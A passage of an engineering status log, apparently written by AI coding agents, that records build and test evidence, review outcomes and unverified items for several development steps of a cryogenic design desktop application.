- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane3`: `wincross compile check PASSED`. Objects compiled and newer than the source: `cryostudio.dir/export_field_vtk.cpp.obj`, `cryostudio_export_field_vtk_test.dir/export_field_vtk.cpp.obj` and `.../tests/export_field_vtk_test.cpp.obj`. Nothing was executed.
- `gates:web`: not run; nothing under `src/`, `validation/`, `scripts/` or the package files changed.
- Manual loop run: `cryostudio --open native/tests/fixtures/plate-e13-loop-2x1.design.json --plate-use-sample --run-plate-loop --export-dir <dir> --export-time 2026-01-01T00:00:00Z`: exit 0, four `plate-e2e: wrote` lines, the last `.../temperature_field.vtk`. Line 2 (this run predates the code commit and names the 1C.3 base build 8324ac6022a7; the review re-ran it on 5f98573 with the same input hash and a byte-identical VTK): `Cryo Studio dev (8324ac6022a7) fnv1a64:8352c4fbcc29702e units=m,C`; `plate_summary.csv` `# input_hash: fnv1a64:8352c4fbcc29702e` (equal). A second run with `--export-time 2031-05-05T05:05:05Z` gave a byte-identical VTK (`cmp`).
- A stand-alone Python parse (struct, no VTK) of the e1 file from the test: `DIMENSIONS 61 61 9`, `ORIGIN 0 0 0`, `SPACING 0.001 0.001 0.001` (a 60 x 60 x 8 mm plate, so the bounds are 0 to 0.06 m), 28800 cells, 23200 finite T_C values in 4.03 to 7.33 C, 5600 NaN, and exactly the cells with solid 0; the file ends after the solid block's LF. This checks the layout the writer claims, not that a VTK reader accepts it.

Changed sentences (D-E17-6, [F] ruling 2):

- Spec 1C, "Field export": was "Coordinates are mm, temperature °C." Now "Coordinates are metres, as the result stores them (D-E17-6), and temperature is °C; the title carries `units=m,C`."
- Draft `export-formats.md`, section "Temperature field: legacy VTK, binary": "Coordinates are in mm and temperature in degrees C." became "Coordinates are in metres, as the result stores them, and temperature is in degrees C."; "Line 2: `<releaseLine()> <input_hash> units=mm,C`" became "units=m,C"; "ORIGIN <origin x mm> <origin y mm> <origin z mm>" became "ORIGIN <origin x m> <origin y m> <origin z m>"; "SPACING <dx_mm> <dx_mm> <dx_mm>" became "SPACING <dx m> <dx m> <dx m>"; "<per cell, mm, from min ..." became "<per cell, m, from min ...".
- Review fix (should_fix): spec 1C line 3, the summary. Was: "Every file carries a stamp (app version, commit, engine version, input hash, mesh size) and uses screen units." Now: "Every CSV carries a stamp (app version, commit, engine version, input hash, mesh size) and uses screen units; the PNG footer names the commit and the input hash; the VTK title carries the release line and the input hash, and the field is in metres and °C (D-E17-6)." This also covers the reviewer's note that the VTK title carries no engine version or mesh size.
- Not changed: the draft's "Units: every GUI CSV uses screen units" (it speaks of CSV only, so it holds). Open question 2 and the mesh descriptor rules (`dx_mm`, `min_cell_mm`, `max_cell_mm`) are as they were.

Not verified here: ParaView itself (owner's walkthrough, test 12 step 4) and any VTK reader (`vtkDataSetReader`): installing the `vtk` wheel into a scratchpad virtual environment was refused by the permission system, so the cell count, T_C range and bounds were not read by a VTK reader. The Windows ctest run of `export_field_vtk` and `export_e2e_plate`. An adaptive field written end to end through the CLI (no fixture runs Adaptive through `--run-plate`; test 7 covers the adaptive writer).

### P5 — Filtered predicates for the Adaptive geometry (2026-11-24, branch `agent/e17/p5-filtered-predicates`)

Built on `agent/e17-e18-integration` at `750efbb` in worktree `/home/jiachengliu/cryo-wt/lane5`, preset `dev-linux-gcc`. Code commit `f8a3f01`; this entry and the audit section are the docs-only evidence commit after it. The design, the identity evidence, the fallback rates and the timing are in the audit, [e17-long-double-audit.md](e17-long-double-audit.md), Cost, "P5: filtered predicates". The bounds are derived in comments in `native/libs/plate/src/adaptive_geometry.cpp` (block "Filtered predicates", error model M1 to M3, one paragraph per site).

What changed: `adaptive_geometry.cpp` gains six filters (`triangleBox`, `rayBox`, the ray/triangle test, and the prune, child order and per-triangle no-op of the nearest-normal search), per-triangle `double` data computed once in `validate`, and wrappers in `Geometry` that call a filter and otherwise the unchanged double-double expression. New private header `adaptive_filters.hpp`: a test-only switch (`setPredicateFiltersForTesting`, read once per preparation) and per-thread counts of decisions and fallbacks; no design field, flag or UI reaches it. `plate::adaptive_geometry` gains the on/off identity case. `adaptive_channels.cpp`, `double_double.hpp` and `adaptive_mesh.cpp` are unchanged. No contract header changed.

Commands and the lines relied on (harness outside the repo, `/tmp/claude-1000/-home-jiachengliu/e9e91850-8b21-486d-ad81-fdb6115caf12/scratchpad/p5/`, adapted from P2's `p2-audit/`):

- Corpus: `mkvar.sh U HEAD` (base) and `mkvar.sh F WT` (instrumented copies, hash extended to every `GeometryPreparation` field), `run.py` over the 117 ctests whose executables contain the three files, `cmp.py`: `U tag=U: 117/117 passed`, `F tag=F: 117/117 passed`, `records {'MESH': 266, 'GEOM': 223, 'CHAN': 14} differ {}`. After the test change, the base with an inert stub of the switch against this change: `F2 tag=F2: 117/117 passed`, `records {'MESH': 281, 'GEOM': 240, 'CHAN': 14} differ {}` (the stubbed base fails only `plate::adaptive_geometry`, at the new check that the filters fell back, as it must).
- Wide probe (`probe/run.sh`, 6 shards): `cmp out/U.txt out/F.txt` and `cmp out/U.geom out/F.geom` both silent, `PROBE-IDENTICAL`; the same with `PROBE_FILTERS=0` (filters forced off): `OFF-IDENTICAL`, and no filter counted. 2,394 outcome lines and 3,799 full-field records.
- Fallbacks, probe: `TriangleBox decided=14938267 fellBack=1173992`, `RayBox decided=213774944 fellBack=12193517`, `RayTriangle decided=18306076 fellBack=0`, `NearestPrune decided=21444557 fellBack=1538770`, `NearestOrder decided=13983946 fellBack=986532`, `NearestTriangle decided=38520653 fellBack=8840784`. Corpus: 18.4%, 5.9%, 14 of 2,384,969, 4.2%, 4.5%, 20.4%.
- Adversarial check (`fuzz/fuzz.cpp`, which includes the source under test; seeds 11 to 16, 5 million iterations each): `WRONG 0` at every site, with fallbacks at every site (`RayTriangle decided 33198798 fellBack 4298786`). Mutation (every filter margin divided by `2^{20}`): `TriangleBox ... WRONG=26`, `RayBox ... WRONG=111`, `RayTriangle ... WRONG=10257`, `NearestPrune ... WRONG=381`, `NearestOrder ... WRONG=1364`, `NearestTriangle ... WRONG=10021` (2 million iterations).
- Battery mutation: with every margin divided by `2^{40}` (temporary edit, restored, never committed) `plate::adaptive_geometry` printed `FAIL: filtered predicates leave every preparation field bit-identical` and `filter identity: SamplePlate at 1 m`.
- Timing (`perf/time.sh after 5 cur filt dbl`, five interleaved runs, minimum): preparation `sample-e0` 191.3, 52.8 and 30.2 ms (P2, P5, `double`), `contact-assembly` 9.3, 4.8, 2.5 ms, `curved-cavity` 24.3, 10.8, 8.3 ms; automatic `sample-e0` 4.59, 3.34, 3.17 s and `curved-cavity` 0.283, 0.160, 0.137 s; `cryostudio::e16_defaults` 57.05, 53.09, 52.65 s. `resultFnv1a64` identical between P2 and P5 on all five benchmark runs. Profile (`perf/prof.sh`): the Adaptive geometry code takes 43% then 13.5% of the fixed-mesh `sample-e0` samples and 8.4% then 1.6% of `e16_defaults`.

Gate commands and results (on the committed code, `f8a3f01`):

- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 native`: `native build OK`, `100% tests passed, 0 tests failed out of 249`, `native ctest gate PASSED (log: /home/jiachengliu/cryo-wt/lane5/.gate-logs/native-ctest-20261124-013954.log)`. In that run `plate::adaptive_geometry` passed in 0.87 s, `plate::adaptive_channels` in 0.88 s, `plate::adaptive_plate` in 2.90 s, `cryostudio::e16_defaults` in 55.89 s.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane5`: `[217/217] Linking CXX executable apps/cryoparity/cryoparity.exe`, `wincross compile check PASSED` (log `.gate-logs/wincross-20261124-014057.log`, which shows `adaptive_geometry.cpp` and its test compiled with mingw-w64). Compile only.
- `gates:web`: not run. No file under `src/`, `validation/`, `scripts/` or the package files changed.

Not executed here: the Windows battery and the Windows timing (the filters' speed-up there is unmeasured; the outputs cannot differ from the unfiltered code on any platform where the error model holds, which is the same IEEE `double` model the double-double code already needs); MSVC. The bounds use the double-double division and square-root error that P2 measured but did not prove (residual risk 2), as the unfiltered code does.

### Wave 6 merge on Linux aarch64 (2026-11-24)

Steps 1B.1, 2B.4, 1C.3, 1C.4, 2C.4 and P5 merged into `agent/e17-e18-integration` as PRs #104 to #109, in that order. Each was built by one agent and reviewed by a second; 1C.3 and 1C.4 took two review rounds, the others one. The [F] read covered the `app_state.hpp` diff and the commit and restore code of 1B.1, and every filter and bound of P5 ([F] rulings 32 to 34; E18 rulings 24 and 25).

Gates on the combined tree at `974bc6d`, before the push:

- `gates.sh <integ> native`: `native build OK`, `100% tests passed, 0 tests failed out of 255`, `Total Test time (real) = 56.29 sec` (log `native-ctest-20261124-015035.log`). The six new tests are `app::edit_history`, `cryostudio::port_placement_model`, `cryostudio::export_e2e_plate`, `cryostudio::export_e2e_cycle`, `cryostudio::export_field_vtk` and `cryostudio::plate_e2e_thin`.
- `wincross.sh <integ>`: `wincross compile check PASSED`.
- The web gate was not run: no step changed anything under `src/`, `validation/`, `scripts/` or the package files.

After each append/append merge of a status file, every step's evidence section was checked to be one unbroken block in the merged file.

Not verified here: every `_WIN32` path of these steps (compiled, not run), the window (radios, hint and wireframe of 2B.4; the interim undo behaviour of ruling 32), a VTK reader loading the exported field, and the P5 timing on Windows.

### 1B.2 — Document subtree preservation (2026-11-24, branch `agent/e17/1b.2-doc-preservation`, IN REVIEW)

Linux session, aarch64, GCC 13.3, `dev-linux-gcc`. Code commit `736e3f5`; this entry is the docs-only commit after it.

Scope taken from spec 1B's change table, the part its section "Settled lines and document preservation" gives this step: `edit_history.hpp` and `edit_history.cpp` (the doc companion slice, its capture, token-exact compare, write-back and byte estimate, and its arm in the non-geometry budget); `app_state.cpp` (`docGeneration_` bumps, the companion's capture in refresh and commit, and its write-back on restore); `app_state.hpp` (`docGeneration_`, the history comment); `edit_history_test.cpp` (tests 1 and 2 and the companion's rules). No other file changed. Not taken: the workshop slice, the marks in `interaction.cpp` and `tube_inspector.cpp` and the settle helper and settle on restore (1B.3), the restore order and physics key (1B.4), the shell (1B.5).

What was built.

- `AppState::docGeneration_` (private, `mutable`) advances in `serializeDesign` (which patches `doc_`), in `loadDesign` and `newDesign` (which replace it) and when a restore writes a companion back. Nothing else writes `doc_`: a grep of `libs/app/src` for `doc_` finds only the constructor, `serializeDesign`, `loadDesign` and `newDesign`.
- `DocumentSnapshot` gains `doc`, a `DocSlice` holding copies of the backing document's top-level `nodes`, `edges` and `workshop` subtrees (each `std::nullopt` when the key is absent) and a byte estimate fixed at capture. It is the byte backing of the graph and workshop sections, not a section: it never decides a step and never enters `documentKey()`.
- Capture. `DocumentHistory::currentDocGeneration` records the generation `current`'s companion reflects. Refresh (at begin and before a restore) and commit read the document only when `docGeneration_` moved; they then compare the three subtrees token for token (same keys in the same order, same JSON type, bitwise-equal doubles; nlohmann's own `==` would call 1 and 1.0 equal) and copy only when they differ, so a save that changed nothing keeps the pointer. A transaction's `before` keeps the companion it began with; a save inside the transaction refreshes the `after` companion. Copies count in `captures`; compares are not counted, so the Plate Lab statistics are unchanged.
- Restore. When the target's companion pointer differs from the one being left, its subtrees are written back into `doc_` (a present key keeps its place in the ordered object, an absent one is erased) and the generation advances. The next `serializeDesign` patches the document the target was saved from, so a node the undo re-adds is back at its old index with its unknown keys, and the restored workshop subtree passes `patchWorkshop`'s sanitize-compare guard untouched when the Workshop state matches it.
- Budget: `DocumentHistory::otherBytes` counts each distinct companion's estimate (value cells, string payloads and object keys) in the 16 MiB for non-geometry slices. The bookkeeping (stacks, serial, trim) is otherwise unchanged.
- What holds: no clock and no randomness; an unchanged companion reuses its pointer; idle frames read no document; the history never calls `markDocumentSaved` or `markDocumentUnsaved`; headless paths open no transaction and copy nothing, and `serializeDesign` output is unchanged (it only advances a counter).

Commands and results.

- `ninja -C native/build/dev-linux-gcc -j 8`: no warnings. No source or test file added, so CMake did not re-run.
- `ctest --test-dir native/build/dev-linux-gcc -R 'app::edit_history' --output-on-failure`: `100% tests passed, 0 tests failed out of 1`. `ctest -L app -j 8`: `100% tests passed, 0 tests failed out of 139`. `ctest -R 'plate_panel_model|plate_import|document_session|save_roundtrip|workshop'`: `100% tests passed, 0 tests failed out of 15`.
- Harness check: with the write-back disabled by a temporary edit (`if (false && …)`), `app::edit_history` printed `FAIL: test 1: after undo serializeDesign() equals S0 byte for byte`, `FAIL: test 1: demo1-cond is the 2nd node again and vendorNote is present`, `FAIL: test 2: ... and serializes to the first save's bytes` and three more test 1 lines; the file was restored from a copy, rebuilt and passed again. Never committed.
- On commit `736e3f5`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 255`, `native ctest gate PASSED` (log `native-ctest-20261124-020956.log`). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED`. `gates:web` not run: no file under `src/`, `validation/`, `scripts/` or the package files changed. No golden, fixture or dump changed.

Acceptance tests in `app::edit_history`.

- Test 1: passes. The fixture `native-workshop-edited-precision.design.json`, read through `CRYO_NATIVE_FIXTURES_DIR` (`cryo::testing::nativeFixturesRoot`), gets `"vendorNote":"keep"` on `demo1-cond`. S0 is `serializeDesign()`; one transaction deletes `demo1-cond` and commits; S1 is `serializeDesign()`. After undo `serializeDesign()` equals S0 byte for byte, with `demo1-cond` the 2nd node and `vendorNote` present; after redo it equals S1; a second undo equals S0 again. Also checked: undo with no save in between; two steps with a save after each, undone and redone; a delete saved inside its own transaction.
- Test 2: passes. The save goes through 1A's save path as `saveWindowDesign` runs it: `saveDesignFileAtomic` to a file in the test's build directory, then `markDocumentSaved`. `documentDirty()` is true after the delete, false after undo with `serializeDesign()` equal to the saved file's bytes, and true after redo. Then the manual script's step 8: saving the deleted state, undo reads dirty and serializes to the first save's bytes, redo reads clean with the second save's bytes. The history itself never calls `markDocumentSaved`.
- Companion rules: two saves that change no subtree and 50 frames after them raise neither `captures` nor `keyBuilds`; saves alone make no step and read clean; the undo state's companion counts in `otherBytes`; the compare is token-exact (1 differs from 1.0, -0.0 from 0.0); write-back keeps a key's place and erases an absent `workshop` key.
- The 1B.1 cases (tests 3, 4 and 8, the Recording rules, restore staleness, dirty, the plate wrappers) pass with no edit. Test 10's tests (`app::geometry_document`, `app::app_state`, `cryostudio::plate_panel_model`, `cryostudio::plate_import`) pass unedited.

Deviations from the spec, recorded.

- Test 1's "Run the settle helper" before S0 is not done: the helper is 1B.3's, and this step has no settle on restore either, so S0 is taken from the fixture as loaded. `deleteNode` does not touch the Workshop state, so nothing regenerates routes between S0 and the undo. 1B.3 inserts the settle call into test 1 when it adds the helper.
- Test 2 drives `saveDesignFileAtomic` and `markDocumentSaved`, the libs/app half of 1A's save path. `afterDocumentSaved` is the shell's hook list in `apps/cryostudio`, which a libs/app test cannot reach; 1B registers nothing there.
- `docGeneration_` also advances in `newDesign` and on a restore's write-back, beyond the spec's "serializeDesign and loadDesign": both change `doc_`. `DocumentHistory` gains `currentDocGeneration`, the companion's counterpart of `currentCycleRevision`.
- The E17-F1 table gets a new 1B.2 row rather than an edit to the 1B.1 row, because rows are append-only and the 1B.1 row was read by [F] under ruling 32.

Not verified here.

- A workshop key absent from the target's companion but present now is erased and, on redo, appended at the end of the document. That is its original place whenever `serializeDesign` created it (it writes the workshop section last). A file with a top-level key after a workshop section that a restore removed would see that key move; no fixture has one.
- The window: not driven in a GUI. Until 1B.5 the shell's undo is Plate Lab's, as ruling 32 records.
- The Windows battery and MSVC; the `_WIN32` side is not involved, and wincross compiled the tree.

### Wave 7 merge on Linux aarch64 (2026-11-24)

1B.2 merged into `agent/e17-e18-integration` with 2B.5 and 2D.1 of E18. On the combined tree:

- `gates.sh native`: `100% tests passed, 0 tests failed out of 256` (log `native-ctest-20261124-032526.log`).
- `wincross.sh`: `wincross compile check PASSED`.
- The web gate was not run: no file under `src/`, `validation/`, `scripts/` or the package files changed.

1B.3 stopped on its brief's stop rule and resumes under [F] ruling 35; 1B.4 and 1B.5 follow it.

### 1B.3 — Workshop slice and settled lines (2026-11-24, branch `agent/e17/1b.3-workshop-slice`, IN REVIEW)

Linux session, aarch64, GCC 13.3, `dev-linux-gcc`. Commits: `23a1be6` (WIP from the earlier agent, which stopped on its brief's stop rule on tests 1 and 2), `b941613` (the ruling, the tests and the fixes below, the code the gates ran on); this entry is the docs-only commit after them.

Scope taken: `edit_history.hpp` and `edit_history.cpp` (the `WorkshopSlice`, its capture, bitwise compare and byte estimate, `settleWorkshopRoutes`, `partNoun` and `nodeNoun` moved here), `app_state.cpp` (the workshop arm in refresh, commit and `pendingMayPush`, the restore arm with selection GC, the settle call and the by-value refresh after it), `interaction.cpp` and `tube_inspector.cpp` (the marks), `edit_history_test.cpp`, `interaction_test.cpp`, and, under [F] ruling 35 only, `routeSync.hpp`, `routeSync.cpp` and `routeSync_test.cpp` for one flag. Not taken: restore order, the physics key and staleness (1B.4); `window_app.cpp`, the Edit menu and shortcuts (1B.5).

What was built.

- Ruling 35. `tubes::RouteSyncArgs::regenerateAutoRoutes{true}`; in `routeSync.cpp` the auto-route branch runs only when it is true (`route->autoRouted && args.regenerateAutoRoutes`); with false the stored waypoints are used as they are, `setRoute` is not called, and the geometry, the anti-loop guard and line write, the samples and the collisions run unchanged. The banner's item 3 says so. `settleWorkshopRoutes` passes false. Every other caller keeps the default.
- `WorkshopSlice {transforms, routes, bytes}` in `DocumentSnapshot::workshop`; `captureWorkshopSlice`, `sameWorkshopValue` (ids and order, gauge ids, autoRouted, every double bitwise; not `operator==`), `estimateWorkshopBytes` (counted once per distinct slice in `otherBytes`). The compare runs every commit because no revision covers the workshop; an unchanged slice keeps its pointer.
- `void settleWorkshopRoutes(AppState&)` in `cryo::app` (declared in `edit_history.hpp`): returns at once when `workshop.routes` is empty; otherwise a local writeback bound to `AppState::setEdgeLine`, `syncRoutesToEngine` at nowMs 0 with `regenerateAutoRoutes = false`, `setRoute` and `setCollisions` bound to `app.workshop`, then `flushAll`. No `syncToGraph`; never marks.
- Restore order in `restoreFromHistory`: graph, ambient, workshop (assign both records, then clear `workshop.selected` if it names no part, route or waypoint index), doc companion write-back, `settleWorkshopRoutes`, 1B.1's staleness block, the plate; then the present state is refreshed by value (graph key and slice if the key differs, workshop slice if the value differs). 1B.4 moves the plate first.
- Labels by site: part drag release `"Move " + nodeNoun` (e.g. "Move compressor"); `commitWaypoints` "Move tube route"; `insertWaypointAt` "Insert waypoint"; waypoint delete "Delete waypoint"; tube delete "Delete tube" (before `deleteTubeEdge`, whose `deleteEdge` would mark "Delete wire"); port-click connect "Connect <part> to <part>" (from `onConnect`); tube inspector "Change tube gauge" and "Delete tube".
- `partNoun(PartKind)` and `nodeNoun(nodes, id)` are now in `edit_history.hpp` and `.cpp`, unchanged; the Builder labels are unchanged.

Which revisions the settle can bump (for 1B.4). `setEdgeLine` is not quiet: when the line it is given differs, it sets `cycleStale` and advances `cycleInputRevision` and `plateInputRevision` (through `invalidateGraphInputs`); an equal line is skipped, and the anti-loop guard cancels the write before it is scheduled. Whether a restore in the tests made the settle write a line: no undo did. In `app::edit_history` the only settle write was the redo in test 5's unflushed case (`demo1-e-comp-cond`, whose dragged route had no flushed line). In `app::interaction` the settle wrote a line on the redo of four gestures (move tube route, delete waypoint, part drag, gauge change), because the `FakeWriteback` never delivers the gesture's line; the redo of insert waypoint, connect and delete tube wrote none (for insert waypoint the likely reason is that the waypoint lies on the straight lead, so the derived line is unchanged; not checked), and no undo wrote one. The fixture's own first settle in `app::interaction` wrote one line (a fresh AppState whose lines were never written). So in a real session, where the writeback flushes within 300 ms or the unmount flush runs, a layout undo or redo bumps nothing; an unflushed gesture's redo does. Measured with a temporary `fprintf` in `settleWorkshopRoutes` and in `restoreFromHistory`, removed before the commit.

Is the loaded fixture a settle fixpoint? Yes, for both the plain and the vendorNote fixture: `graphKey` and `workshopSectionToOjson` are equal before and after one settle, and every routed line already equals its derived line as loaded (`app::edit_history` prints `fixpoint: plain fixture IS a settle fixpoint (lines settled as loaded: yes)`, the same for vendor). `loadFixture` and `loadVendorFixture` still call the settle after the load, as the spec's S0 says.

The two rewritten 1B.1 checks (the settle rewrites a line that does not derive from its route, so the folded change that must come back on redo had to be one the settle keeps).

- Test 4, old: `LineSpec line; line.length = 1.25; line.innerDiameter = 0.0079; line.bendCount = 2;` then `s.setEdgeLine("demo1-e-txv-plate", line);` ("what a writeback tick does"), and at the end `check(lineBack, "test 4: redo returns the present state with the absorbed writeback line")` where `lineBack` looked for `demo1-e-txv-plate` with `line->length == 1.25`.
  New: a real writeback (`tubes::createRouteWriteback` bound to `s.setEdgeLine`). Frame 1: an unmarked `setRoute` of `demo1-e-comp-cond` with waypoint 0's y raised 2 cm, then `schedule` of the line `tubes::resolveRoute` derives from it at nowMs 1000; frame 2: `tick(1299)` and the edge's line is unchanged; frame 3: `tick(1300)` and the line equals the derived one and differs from the old line (the check is not empty). Each frame pushes nothing and the serial and label hold. Closing: after undo and redo, `check(redoneRoute != nullptr && redoneRoute->waypoints == movedRoute.waypoints, "test 4: redo returns the absorbed route change")` and `check(tubes::lineSpecEquals(findEdge(s, kManualEdge)->line, lineAfter), "test 4: redo returns the absorbed writeback line (it derives from the route, so the settle keeps it)")`.
- Recording rules, old: `line.length = 3.5; line.innerDiameter = 0.006;` `s.setEdgeLine("demo1-e-comp-cond", line);` then after undo and redo `check(refreshed, "rules: the unmarked change was folded into the top entry")` with `refreshed` = that edge's `line->length == 3.5`.
  New: the first half is kept (an unmarked change pushes nothing, the top entry keeps its label and serial). The folded change is `setRoute(kManualEdge, foldMoved)` plus `setEdgeLine(kManualEdge, foldLine)` where `foldLine` is derived from that route; after undo and redo `check(foldedRoute != nullptr && foldedRoute->waypoints == foldMoved.waypoints && tubes::lineSpecEquals(findEdge(s, kManualEdge)->line, foldLine), "rules: the unmarked change was folded into the top entry")`.
- The "Deferred to 1B.3" comment in test 3 and the "settle waits for 1B.3" comment before test 1 are replaced.

Commands and results.

- `ninja -C native/build/dev-linux-gcc -j 8`: no warnings. No file was added, so CMake did not re-run.
- At the WIP commit the four stop checks (tests 1 and 2's redo) failed. With the flag the same four pass with S1 taken as the spec says, no settle after the delete: `app::edit_history` after the ruling printed only `FAIL: test 4: redo returns the present state with the absorbed writeback line` and `FAIL: rules: the unmarked change was folded into the top entry`, the two fold checks, which are rewritten above.
- `ctest --test-dir native/build/dev-linux-gcc -R 'app::(edit_history|interaction|routeSync|geometry_document|app_state|document_revision)$|cryostudio::(plate_panel_model|plate_import|port_placement_model|tube_inspector_model|workshop_e2e|workshop_route_cycle|workshop_view_state)$'` passes (they are part of the gate run below).
- Negative control (a), the workshop restore arm skipped (`if (false && workshopChanged)` in `restoreFromHistory`, restored from git afterwards, never committed): `app::edit_history`: `FAIL: test 3: route demo1-e-comp-cond is back with 3 waypoints, gauge 1/2, autoRouted false`, `FAIL: test 3: the new edge is absent from the edges and from the routes`, `FAIL: test 3: the other replaced edge's route is back too`, `FAIL: test 3: the workshop section equals the pre-rewire one`, `FAIL: test 5: ... and the auto tube is auto-routed again with its old waypoints`. `app::interaction`: `FAIL: test 7 insert waypoint: undo restores the routes`, `FAIL: test 7 move tube route: undo restores the routes` and `... undo restores the graph (positions and lines included)`, the same pair for delete waypoint and gauge change, and `FAIL: test 7 part drag: undo restores the transforms` and `... the graph`.
- Negative control (b), the settle returning at once (`if (true) return;`, restored from git, never committed): `app::edit_history`: `FAIL: test 5 (unflushed): after redo the dragged edge's line equals the line derived from its route`. Test 5 as the spec writes it (two flushed drags, undo) did NOT fail without the settle, as the brief predicted: both commits flush, so every entry is already consistent. `app::interaction` also passed, because its fixture is settled by the test itself and an undo restores a settled `before`.
- Negative control (c), the ruling-35 case, with `args.regenerateAutoRoutes = true` temporarily in `settleWorkshopRoutes` (restored with `git checkout`, never committed): `app::edit_history` printed `FAIL: ruling 35: the two remaining auto-routed tubes keep the waypoints they had`, `FAIL: ruling 35: after undo and redo serializeDesign() equals the bytes taken before the undo`, and the four stop checks `FAIL: test 1: after redo serializeDesign() equals S1 byte for byte`, `... undo of the move equals the first save`, `... redo of both equals the second save`, `... redo equals the in-frame save`. With the flag false the test passes.
- Review round 1 (approve, one should_fix, two notes): the doc comment of `settleWorkshopRoutes` in `edit_history.hpp` and the refresh comment in `restoreFromHistory` still described a settle that re-routes. Both corrected (comment-only, no [F] header; `edit_history.hpp` is the step's own file) in the commit after `87f328f`. Negative control (c) added from the notes. The gates below were re-run on that commit.
- On commit `b941613`: `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `100% tests passed, 0 tests failed out of 255`, `native ctest gate PASSED` (log `native-ctest-20261124-032923.log`). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED`. `gates:web` not run: nothing under `src/`, `validation/`, `scripts/` or the package files changed. No golden, fixture or dump changed; `cryostudio::workshop_e2e` and `cryostudio::workshop_route_cycle` pass.
- Re-run on commit `4daa8a8` (the comment fixes; the last commit after it is docs-only evidence): `native build OK`, `100% tests passed, 0 tests failed out of 255`, `native ctest gate PASSED` (log `native-ctest-20261124-033512.log`); `wincross compile check PASSED`.

Acceptance tests.

- Test 3, route part: after undo `demo1-e-comp-cond` has 3 waypoints, gauge "1/2", autoRouted false; the new edge id is absent from the edges and the routes; the other replaced edge's route is back; the workshop section equals the pre-rewire one; every routed line is settled.
- Test 4: the writeback tick through the real writeback, as above.
- Test 5: on the settled fixture with `view = Workshop`, a real writeback, `ctx.workshop = &s.workshop` and the "top" camera: frame 1 at nowMs 0 selects `demo1-e-comp-cond` and drags its waypoint 0 (the press arms `DragWaypoint`, checked), flushes, commits ("Move tube route"); frame 2 at nowMs 100 does the same on the auto-routed `demo1-e-txv-plate`; the writeback is destroyed as `workshopViewUnmounted` does; undo. Every edge with a route that resolves has `lineSpecEquals(edge.line, deriveLineSpec(...))`; the state is frame 1's (the manual tube's waypoint stays moved, the auto tube is auto-routed again with its old waypoints). The unflushed case (a drag committed with no flush, writeback disposed, undo, redo) has a stale line before any restore and a settled one after the redo: it fails with the settle disabled (control (b)).
- Test 7 (`app::interaction`, a fresh `AppState` built like the fixture, settled, with the `FakeWriteback` and `ctx.workshop = &g.workshop`; the existing A to N cases are unedited): each of insert waypoint, move tube route, delete waypoint, part drag ("Move compressor"), gauge change, port-click connect (label checked by prefix, "Connect ") and delete tube makes exactly one entry in one transaction, `commitDocumentEdit()` returns true, `undoLabel()` and the `RestoreReport` label equal the label, and the undo restores the routes, transforms and the graph key with positions. Each asserts the gesture took effect first (`DragWaypoint` or `DragPart` mode after the press, one more edge, the edge gone). A press and release on a part with no movement in a transaction pushes nothing and marks nothing. The gauge case emulates `drawTubeInspector` (open the transaction, `markUserEdit("Change tube gauge")`, `setRoute` with the new gauge id, schedule on the writeback, commit); `tube_inspector.cpp`'s own two marks are checked by reading only, since it is an ImGui adapter with no test harness.
- The ruling's own case (`testRestoreKeepsAutoRoutes`): delete `demo1-cond`, commit, `serializeDesign()`, undo, redo; the two auto-routed tubes `demo1-e-txv-plate` and `demo1-e-plate-comp` keep their waypoints and `serializeDesign()` equals the bytes taken before the undo.
- `app::routeSync`: with the flag false, a stale auto-routed tube keeps its waypoints and `setRoute` is not called; a differing line is still scheduled (derived from the stored waypoints, equal to the manual-route twin's); a matching line is cancelled and nothing is written; the flag defaults to true and then regenerates as before.

Deviations from the spec and the brief, recorded.

- [F] ruling 35 replaces the brief's stop rule on tests 1 and 2 and lifts its ban on `routeSync.cpp` for the one flag. The spec's settle (`settleWorkshop` without `syncToGraph`) also regenerates auto-routes; `settleWorkshopRoutes` does not. The E17-F1 table has a 1B.3 row for `routeSync.hpp`.
- Because the settle never re-routes, the brief's remark that settling a test-7 fixture "moves the auto-route up to its deck" no longer holds: the fresh fixture's route has no waypoints and stays that way, and the gestures aim at points computed from it as the existing E to G cases do (the insert hit point is the existing case's).
- Test 7's redo check compares routes and transforms, not the graph: the `FakeWriteback` never delivers a gesture's line, and the settle on redo derives it.
- The brief's workshop_cli `settleWorkshop` is untouched; it still regenerates (the CLI modes pin their outputs).
- `app_state.hpp`'s comment still says "1B.3 adds the workshop slice": left for 1B.6, since a comment-only change to an [F] header needs an E17-F1 row.

Not verified here.

- The window: not driven in a GUI (ruling 32's interim shell, which opens the transaction every frame in every view; a Workshop gesture is now a step there and its line write arrives up to 300 ms later and is absorbed).
- Whether a Workshop part drag always ends in one commit (the spec's "Not verified"): the tests drive the machine headlessly, one transaction per gesture.
- `tube_inspector.cpp`'s marks at run time (read only; the gauge case emulates them).
- The Windows battery and MSVC; wincross compiled the tree, nothing executed.

### Wave 8 merge on Linux aarch64 (2026-11-24)

1B.3 merged into `agent/e17-e18-integration` with 2C.5, 2C.5b and 2E.1 of E18. On the combined tree:

- `gates.sh native`: `100% tests passed, 0 tests failed out of 257` (log `native-ctest-20261124-060008.log`).
- `wincross.sh`: `wincross compile check PASSED`.
- The web gate was not run: no file under `src/`, `validation/`, `scripts/` or the package files changed.

The account's usage limit ended the wave early: 1B.4 was built and not yet reviewed, and 1B.5 had not started. Both continue in the next wave.

### 1B.4 — Restore order and staleness (2026-11-24, branch `agent/e17/1b.4-restore-order`, IN REVIEW)

Linux session, aarch64, GCC 13.3, `dev-linux-gcc`. Code commit `d260017`; this entry is the docs-only commit after it.

